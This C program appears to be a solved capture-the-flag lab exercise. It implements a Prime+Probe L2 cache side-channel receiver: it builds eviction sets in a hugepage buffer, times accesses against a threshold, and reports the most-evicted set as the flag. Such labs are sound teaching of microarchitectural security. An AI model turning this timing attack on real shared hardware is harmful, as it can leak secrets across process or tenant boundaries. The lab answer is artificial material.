#include "util.h"
// mman library to be used for hugepage allocations (e.g. mmap or posix_memalign only)
#include <sys/mman.h>

#define BUFF_SIZE (1<<21)
#define CACHE_LINE_SIZE 64
#define L2_SIZE 1048576
#define L2_ASSOCIATIVITY 16
#define L2_NUM_OF_SETS  (L2_SIZE / (L2_ASSOCIATIVITY * CACHE_LINE_SIZE))
#define L2_L3_THRESHOLD 130     // (Threshold from 1.5.txt) + 12

// Iterates through the frequency array to find which value has the highest count
int mode(int frequency[], int length) {
    int max_count = 0;
    int most_occurring_value = 0;

    for (int i = 0; i < length; i++) {
        if (frequency[i] > max_count) {
            max_count = frequency[i];
            most_occurring_value = i;
        }
    }

    return most_occurring_value;
}

int main(int argc, char const *argv[]) {
    int flag = -1;

    // Put your capture-the-flag code here
    void *buf= mmap(NULL, BUFF_SIZE, PROT_READ | PROT_WRITE, MAP_POPULATE |
    	                MAP_ANONYMOUS | MAP_PRIVATE | MAP_HUGETLB, -1, 0);

    if (buf == (void*) - 1) {
        perror("mmap() error\n");
        exit(EXIT_FAILURE);
    }

    *((char *)buf) = 1; // dummy write to trigger page allocation

    volatile uint8_t *eviction_sets[L2_NUM_OF_SETS][L2_ASSOCIATIVITY];
    uintptr_t base_address = (uintptr_t) buf;

    // Stores the frequency of each inferred value within a 10,000-sample window to reduce noise
    // by selecting the most frequent value
    int frequency[L2_NUM_OF_SETS] = {0};

    // Shuffles the set indices to hinder the prefetcher's effectiveness
    int shuffled_set_indices[L2_NUM_OF_SETS];
    for (int i = 0; i < L2_NUM_OF_SETS; i++) {
        shuffled_set_indices[i] = i;
    }

    srand(time(NULL));

    for (int i = 0; i < L2_NUM_OF_SETS - 1; i++) {
        int j = i + rand() / (RAND_MAX / (L2_NUM_OF_SETS - i) + 1);
        int temp = shuffled_set_indices[i];
        shuffled_set_indices[i] = shuffled_set_indices[j];
        shuffled_set_indices[j] = temp;
    }

    // Builds 1024 eviction sets, one per set (16-way associative, matching the L2 cache architecture)
    for (int set = 0; set < L2_NUM_OF_SETS; set++) {
        for (int way = 0; way < L2_ASSOCIATIVITY; way++) {
            // Offsets by (Set Index * 64) to select the correct set
            // Multiplies (Way * 64 * 1024) as a stride to wrap around within that set
            uintptr_t offset = set * CACHE_LINE_SIZE + way * CACHE_LINE_SIZE * L2_NUM_OF_SETS;
            eviction_sets[set][way] = (volatile uint8_t *) (base_address + offset);
        }
    }

    for (int step = 0; step < 10000; step++) {
        for (int set = 0; set < L2_NUM_OF_SETS; set++) {
            // Primes the eviction set
            int shuffled_set = shuffled_set_indices[set];

            for (int way = 0; way < L2_ASSOCIATIVITY; way++) {
                volatile uint8_t tmp = *eviction_sets[shuffled_set][way];
            }

            // Probes the eviction set
            for (int way = L2_ASSOCIATIVITY - 1; way >= 0; way--) {
                uint64_t measured_time = measure_one_block_access_time((uint64_t)eviction_sets[shuffled_set][way]);
                if (measured_time >= L2_L3_THRESHOLD) {
                    frequency[shuffled_set]++;
                }
            }
        }
    }

    flag = mode(frequency, L2_NUM_OF_SETS);
    printf("Flag: %d\n", flag);
    return 0;
}
